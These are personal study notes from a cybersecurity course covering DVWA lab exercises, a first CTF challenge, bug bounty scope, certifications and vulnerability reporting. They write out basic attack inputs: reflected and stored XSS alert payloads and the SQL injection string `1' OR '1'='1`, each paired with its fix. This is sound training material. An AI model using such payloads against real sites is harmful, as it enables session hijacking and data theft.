- 12.15 (Web Hacking) — the theory behind SQL injection.
- 8.2 (OWASP Top 10) — injection is #1.
- 8.4 (Secure Coding) — prepared statements.
- 7.6 (Docker) — how the lab is built.
- 12.42 (TryHackMe) — the next step in lab practice.

## Exploit 2 — XSS (Cross-Site Scripting)

### Reflected XSS
- Payload: `<script>alert('Hacked!')</script>`
- Result: Popup appeared immediately.
- Source Code: `$html .= '<pre>Hello ' . $_GET['name'] . '</pre>';`
- Vulnerability: The input is concatenated directly into the HTML without encoding.

### Stored XSS
- Payload: `<script>alert('Persistent Hack!')</script>` in the guestbook message.
- Result: Popup appeared immediately, and **again on every page refresh**. The payload is saved in the database.
- Vulnerability: The app saves the raw script to the DB and prints it unescaped to all visitors.

### Why it's dangerous (Real-world)
- `alert()` is just a proof of concept.
- A real attacker uses `document.cookie` to steal session tokens (Session Hijacking).
- Stored XSS affects every user who views the page.

### The Fix
- **Reflected:** Use `htmlspecialchars($_GET['name'])` in PHP to encode output.
- **Stored:** Encode on output (and sanitize on input if needed).
- Encoding turns `<script>` into `&lt;script&gt;`, so the browser displays it as text instead of executing it.### XSS Drill (Reflected & Stored)
- **Reflected XSS:** Payload runs immediately from the URL. Affects only the person who clicks the link.
- **Stored XSS:** Payload is saved in the DB and runs for every visitor. Much more dangerous.
- **The hole:** Concatenating user input into HTML (`echo $_GET['name']`).
- **The fix:** Output encoding (`htmlspecialchars()`). Turns executable tags into harmless text.
- **Real-world impact:** Session hijacking, defacement, stealing credentials.

## CTF Basics — First Web Challenge

### Challenge: The Hidden Login
- Setup: Served a fake login page via Python HTTP server.
- Target: http://localhost:8080
- Goal: Find the hidden admin password and flag.

### The Solve
- Opened the page in the browser.
- Used "View Page Source" (view-source:http://localhost:8080).
- Found HTML comments left by the developer:
  - `<!-- Admin Password: SuperSecretAdmin123 -->`
  - `<!-- Flag: FLAG{SOURCE_CODE_LEAKED} -->`

### Why it worked
- Developers often leave sensitive info in comments.
- The frontend code is always visible to the user.
- "Security through obscurity" (hiding a comment) doesn't work.

### Lesson
- Always check the source code.
- CTFs are puzzles. The answer is usually in plain sight if you know where to look.
- This is a real vulnerability class (Information Disclosure).
## 12.43 CTF Basics — Phase B DONE ✅

Solved my first Web Exploitation CTF challenge by inspecting the HTML source code.
Learned how to approach CTF puzzles and find hidden data.

### Core concepts
- **CTF (Capture The Flag):** A gamified cybersecurity challenge. Find the hidden "flag" (usually `FLAG{...}`).
- **Categories:** Web Exploitation, Cryptography, Forensics, Reverse Engineering, Binary Exploitation.
- **Information Disclosure:** Leaking sensitive data (passwords, keys, flags) through comments, error messages, or exposed files.
- **View Page Source:** The most basic recon tool. Always check what the server sends to the browser.
- **Caesar Cipher:** A basic substitution cipher (shift letters by N).

### The drill (what I actually did)
- Created a local vulnerable HTML page.
- Served it on port 8080.
- Inspected the source code and found the flag in an HTML comment.
- Decoded a Caesar cipher in the gate question.

### Things I saw
- The flag was literally sitting in the source code.
- Developers leave comments and secrets behind.
- Security through obscurity is not security.

### My own words (locked in)
- CTFs are puzzles. Look for the obvious first.
- Always check the page source.
- Never put secrets in HTML comments.
- The first CTF is the hardest. Once you know the format, it gets easier.

### Connection to other topics
- 12.11 (Reconnaissance) — view source is the first step.
- 12.15 (Web Hacking) — information disclosure.
- 12.41 (Hacking Lab) — the lab you built.
- 9.3 (Problem Solving) — CTFs are pure problem solving.

## Bug Bounty Drill — Scope & Reporting

### The Trap
Tested `blog.acme.com` when the scope only allowed `*.acme.com` and `api.acme.com`.
Result: No payout, possible legal action, account banned.

### What I learned about Scope
- **In-Scope:** What you are allowed to hack. (Domains, IPs, apps).
- **Out-of-Scope:** What is strictly forbidden. (Staging servers, third-party tools).
- **Vulnerability Types:** Some programs only want SQLi/RCE, not clickjacking.
- **Safe Harbor:** The legal protection for researchers who follow the rules.

### HackerOne Report Template
- Title
- Severity (CVSS)
- Description
- Steps to Reproduce
- Impact (Business risk)
- Remediation (How to fix it)
- Supporting Material (Screenshots, logs)

### Lesson
- Scope is the law.
- Read it three times before you touch anything.
- An out-of-scope bug is a crime, not a bounty.
- A good report explains the *impact* to the business, not just the technical payload.

## Certifications Roadmap — Audit & Strategy

### The Rule
- **Keep:** Industry vendor certs (Cisco, IBM, AWS, Microsoft, ISC2, CompTIA).
- **Drop:** Basic learning platform certs (UniAthena, Udemy, SoloLearn) if they duplicate skills already proven by projects.

### My Audit
**Keep (Added to Resume & LinkedIn):**
- Junior Cybersecurity Analyst Career Path (Cisco Networking Academy)
- Introduction to Cybersecurity (Cisco Networking Academy)
- Artificial Intelligence Fundamentals (IBM SkillsBuild)

**Drop (Not useful for Security/Backend roles):**
- Basics of Python (UniAthena) — Projects prove this better.
- Essentials of MS Excel (UniAthena) — Irrelevant to tech roles.

### The Strategy
- Don't pay for certs right now (no money).
- Use free vendor training (ISC2 CC, AWS Skill Builder, Microsoft Learn).
- Let projects be the main proof; certs are the supporting evidence.

### Lesson
- Certs don't replace projects. They complement them.
- Keep high-value, drop fluff.
- Free vendor certs are just as valuable as paid ones.

## 12.45 Certifications Roadmap — Phase B DONE ✅

Audited existing certifications and built a strategy for future ones.
Learned the difference between high-value vendor certs and low-value fluff.

### Core concepts
- **Vendor Certs (Keep):** Cisco, IBM, AWS, Microsoft, ISC2, CompTIA, Fortinet. They prove industry-standard knowledge.
- **Fluff Certs (Drop):** Udemy, SoloLearn, UniAthena basics. They make a portfolio look padded.
- **The Rule:** If it duplicates what your projects already prove, leave it off.
- **Free vs. Paid:** ISC2 CC, Cisco Skills for All, AWS Skill Builder, and Microsoft Learn offer free training with recognized badges.
- **Certifications vs. Projects:** Projects prove you can *build*. Certs prove you can *learn structured theory*. You need both.

### The drill (what I actually did)
- Reviewed 5 certificates.
- Kept 3 (Cisco x2, IBM x1) for their industry recognition.
- Dropped 2 (UniAthena Python/Excel) as fluff.
- Added the 3 good ones to the Resume and LinkedIn.

### Things I saw
- A "Basics of Python" cert looks worse than no cert when you have advanced Python projects.
- Cisco and IBM carry weight with hiring managers.
- Free certifications from top vendors are just as good as paid ones for entry-level roles.

### My own words (locked in)
- Keep Cisco, IBM, AWS, Microsoft, ISC2, CompTIA.
- Drop Udemy and basics.
- Don't pay for certs yet. Use free vendor training.
- Projects prove ability. Certs prove dedication.
- Never pad a resume with fluff.

### Connection to other topics
- 9.7 (Resume & LinkedIn) — where these certs live.
- 9.8 (Interview Prep) — talking about what you learned in them.
- 12.44 (Bug Bounty) — real-world proof > certificates.
- 9.5 (Portfolio) — the live proof.

## Security Portfolio Drill

### The Goal
Create a professional vulnerability report that proves I can find, exploit, and document a security flaw.

### What I did
- Used the DVWA lab from 12.41.
- Executed a SQL injection (`1' OR '1'='1`) to dump the users table.
- Analyzed the vulnerable PHP code.
- Wrote a report with: Summary, Severity, Steps to Reproduce, Evidence, Root Cause, and Remediation.

### Lesson
- A security portfolio is not a list of tools. It is a list of proof.
- The report is more important than the exploit.
- A well-written report shows you understand the vulnerability, not just the payload.
## 12.46 Security Portfolio — Phase B DONE ✅

Created a professional vulnerability report for the DVWA SQL injection.
Learned that documentation is just as important as exploitation.

### Core concepts
- **Security Portfolio:** A collection of write-ups, reports, and proof-of-concept exploits.
- **Vulnerability Report:** A structured document (Summary, Severity, Steps, Evidence, Root Cause, Remediation).
- **Proof over Tools:** A report is stronger than a screenshot.
- **Remediation:** The fix (prepared statements, input validation).
- **CVSS:** The scoring system for vulnerabilities (High = 8.8).

### The drill (what I actually did)
- Wrote `writeup-01-sqli.md` with the full report from the DVWA lab.
- Included the payload, the expected vs. actual behavior, the vulnerable PHP code, and the fix.

### Things I saw
- A screenshot can be faked. A report cannot.
- Documenting the root cause proves you understand the bug.
- The remediation section proves you can fix it, not just break it.

### My own words (locked in)
- A report shows you did it and know how to document.
- Proof of impact > screenshot of a hack.
- Remediation is the most important part of the report.

### Connection to other topics
- 12.41 (Hacking Lab) — where I found the bug.
- 12.15 (Web Hacking) — the theory of SQLi.
- 12.40 (Reporting) — how to write it.
- 12.44 (Bug Bounty) — the real-world application.
